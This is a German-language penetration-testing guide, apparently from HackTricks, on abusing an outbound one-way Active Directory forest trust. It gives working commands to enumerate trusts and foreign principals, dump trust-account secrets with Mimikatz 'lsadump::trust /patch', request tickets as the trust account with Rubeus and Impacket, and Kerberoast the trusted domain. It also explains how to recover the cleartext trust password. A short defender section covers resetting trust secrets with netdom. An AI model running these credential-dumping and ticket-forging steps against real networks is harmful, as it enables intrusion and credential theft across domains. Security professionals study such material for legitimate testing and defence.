# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Externe Domäne einer Gesamtstruktur – unidirektional (ausgehend)

{{#include ../../banners/hacktricks-training.md}}

In diesem Szenario **Ihre Domäne** **vertraut** einigen **Berechtigungen** für Prinzipale aus einer **anderen Domäne/Forest**.

## <span class="translation-source-anchor" id="enumeration"></span>Aufzählung

### <span class="translation-source-anchor" id="outbound-trust"></span>Ausgehende Vertrauensstellung

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Wenn das AD-Modul verfügbar ist, untersuchen Sie auch direkt das **Trusted Domain Object (TDO)** . So erhalten Sie die unverarbeiteten, LDAP-basierten Vertrauensstellungsdaten, die Sie später benötigen, um zu entscheiden, ob der einfache Weg über **FSP-/Gruppenmissbrauch** oder **Missbrauch des Vertrauensstellungskontos** führt:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Sie sollten außerdem ermitteln, wo den fremden Prinzipalen aus `CN=ForeignSecurityPrincipals` tatsächlich Zugriff gewährt wurde. Häufige Erfolge sind:

- **Lokale Administratorrechte** auf einem Server/DC in Ihrer aktuellen Domäne
- Mitgliedschaft in einer **benutzerdefinierten Domänengruppe** mit ACLs für Benutzer/Computer/GPOs
- Berechtigungen zum Ändern von **Computerobjekten**, die später zu [RBCD](resource-based-constrained-delegation.md) führen können, sofern die Vertrauensstellungskonfiguration dies zulässt

## <span class="translation-source-anchor" id="trust-account-attack"></span>Angriff auf das Vertrauensstellungskonto

Wenn eine unidirektionale Vertrauensstellung von Domäne/Forest **B** zu Domäne/Forest **A** erstellt wird (**B vertraut A**), wird in **A** ein **Vertrauensstellungskonto** für **B** erstellt. Aus Sicht der ausgehenden Vertrauensstellung von **A** ist dies nützlich, denn wenn Sie später **B** (die vertrauende Seite) kompromittieren, können Sie dort das Geheimnis der Vertrauensstellung auslesen und sich bei **A** als `B$` authentifizieren.<sup>[[1]](#references)</sup>

Entscheidend ist hierbei, dass sich das Kennwort und die Kerberos-Daten für dieses Vertrauensstellungskonto mit Folgendem von einem Domänencontroller in der **vertrauenden** Domäne extrahieren lassen:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Das funktioniert, weil das in der **vertrauenswürdigen** Domäne erstellte Vertrauensstellungskonto ein aktiviertes Prinzipal ist, das dort letztlich über die grundlegenden Berechtigungen eines normalen Domänenbenutzers verfügt. Das reicht oft aus, um LDAP abzufragen, Tickets anzufordern und den nächsten Eskalationspfad zu finden.<sup>[[1]](#references)</sup>

Wenn `ext.local` die **vertrauende** Domäne und `root.local` die **vertrauenswürdige** Domäne ist, wird in `root.local` ein Benutzerkonto namens `EXT$` erstellt. Das Auslesen der Vertrauensschlüssel aus `ext.local` liefert Zugangsdaten, die sich als `root.local\EXT$` bei `root.local` verwenden lassen:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Verwenden Sie anschließend den extrahierten **RC4** -Schlüssel, um sich in `root.local` als `root.local\EXT$` zu authentifizieren:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Fragen Sie dann die vertrauenswürdige Domäne als dieser Prinzipal ab, zum Beispiel indem Sie einen hochwertigen SPN in `root.local` per Kerberoasting angreifen:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Unter Linux

Wenn Sie den **RC4** -Schlüssel des Vertrauensstellungskontos wiederhergestellt haben, funktioniert derselbe Ansatz unter Linux mit Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Wird **RC4** nicht akzeptiert, verwenden Sie stattdessen das wiederhergestellte **Klartextkennwort** (oder abgeleitete **AES** -Schlüssel) und nutzen Sie die üblichen Abläufe für [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) und [Kerberoast](kerberoast.md) von diesem Ausgangspunkt aus erneut.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Fallstricke bei Schlüsselmaterial

Verwechseln Sie **Vertrauensschlüssel** nicht mit **Anmeldedaten des Vertrauensstellungskontos**:<sup>[[1]](#references)</sup>

- Bei einer unidirektionalen Vertrauensstellung speichern beide Seiten ein **TDO**, aber das tatsächliche **`EXT$`-Benutzerkonto existiert nur in der vertrauenswürdigen Domäne**.
- Das aktuelle Kennwort des Vertrauenskontos ist im Vertrauensgeheimnis des TDO hinterlegt (`NewPassword` / aktueller Vertrauensschlüssel).
- Der **RC4** -Vertrauensschlüssel ist das am einfachsten wiederverwendbare Artefakt für `asktgt` als Vertrauenskonto; bei Standardkonfigurationen ist dies meist der funktionierende Verschlüsselungstyp, da für das Vertrauenskonto `msDS-SupportedEncryptionTypes` häufig nicht festgelegt ist.
- Wenn Sie an **AES-Vertrauensschlüssel** denken, beachten Sie, dass diese nicht mit den AES-Schlüsseln des Vertrauenskontos austauschbar sind, da sich die Salts unterscheiden.

Für die auf dieser Seite beschriebene Technik sollten Sie daher vorzugsweise entweder das ausgelesene **RC4** -Material oder das wiederhergestellte **Klartext** -Kennwort verwenden.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Klartextkennwort der Vertrauensstellung ermitteln

Im vorherigen Ablauf wurde der Vertrauens-Hash anstelle des **Klartextkennworts** verwendet (das ebenfalls von **mimikatz ausgelesen** wird).<sup>[[1]](#references)</sup>

Das Klartextkennwort lässt sich ermitteln, indem die \[ CLEAR ]-Ausgabe von mimikatz aus dem Hexadezimalformat umgewandelt und die Nullbytes `\x00` entfernt werden:<sup>[[1]](#references)</sup>

![Angriff auf Vertrauenskonten – Klartextkennwort der Vertrauensstellung ermitteln: Das Klartextkennwort lässt sich ermitteln, indem die Ausgabe ( CLEAR ) von mimikatz aus dem Hexadezimalformat umgewandelt und alle Null...](<../../images/image (938).png>)

Manchmal muss beim Einrichten einer Vertrauensstellung ein Benutzerkennwort dafür eingegeben werden. In dieser Demonstration ist der Schlüssel das ursprüngliche Kennwort der Vertrauensstellung und daher für Menschen lesbar. Wenn der Schlüssel regelmäßig geändert wird (Standard: alle 30 Tage), ist der Klartext in der Regel nicht mehr für Menschen lesbar, aber technisch weiterhin verwendbar.<sup>[[1]](#references)</sup>

Das Klartextkennwort kann für eine normale Authentifizierung als Vertrauenskonto verwendet werden, statt ein TGT mit dem Kerberos-Geheimschlüssel des Vertrauenskontos anzufordern. Hier wird `root.local` von `ext.local` aus nach Mitgliedern von `Domain Admins` abgefragt:<sup>[[1]](#references)</sup>

![Angriff auf Vertrauenskonten – Klartextkennwort der Vertrauensstellung ermitteln: Das Klartextkennwort kann für eine normale Authentifizierung als Vertrauenskonto verwendet werden, statt ein TGT anzufordern...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Praktische Einschränkungen

> [!WARNING]
> Vertrauenskonten sind umständliche Sicherheitsprinzipale. Interaktive Anmeldungen wie **RUNAS / Konsole / RDP** sind hier nicht der vorgesehene Weg, und **NTLM** -Authentifizierungsversuche können mit `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT` fehlschlagen. Setzen Sie stattdessen auf **Kerberos-Netzwerkanmeldungen** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Hinweis zu Persistenz und Bereinigung

Wenn die Verteidiger erkennen, dass die vertrauende Domäne kompromittiert wurde, sollten sie das Vertrauensgeheimnis auf **beiden Seiten** mit `netdom trust ... /resetOneSide ...` ändern. Aus Sicht eines Operators ist dies wichtig, weil ein **manuelles Zurücksetzen das alte Vertrauensmaterial sofort ungültig macht**, während bei der normalen Kennwortrotation der Vertrauensstellung während des Wechsels aktuelle und vorherige Werte erhalten bleiben.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [SID-Filter als Sicherheitsgrenze zwischen Domänen? (Teil 7) – Angriff auf Vertrauenskonten – von der vertrauenden zur vertrauenswürdigen Domäne](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Wiederherstellung einer AD-Gesamtstruktur – Zurücksetzen eines Vertrauenskennworts](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
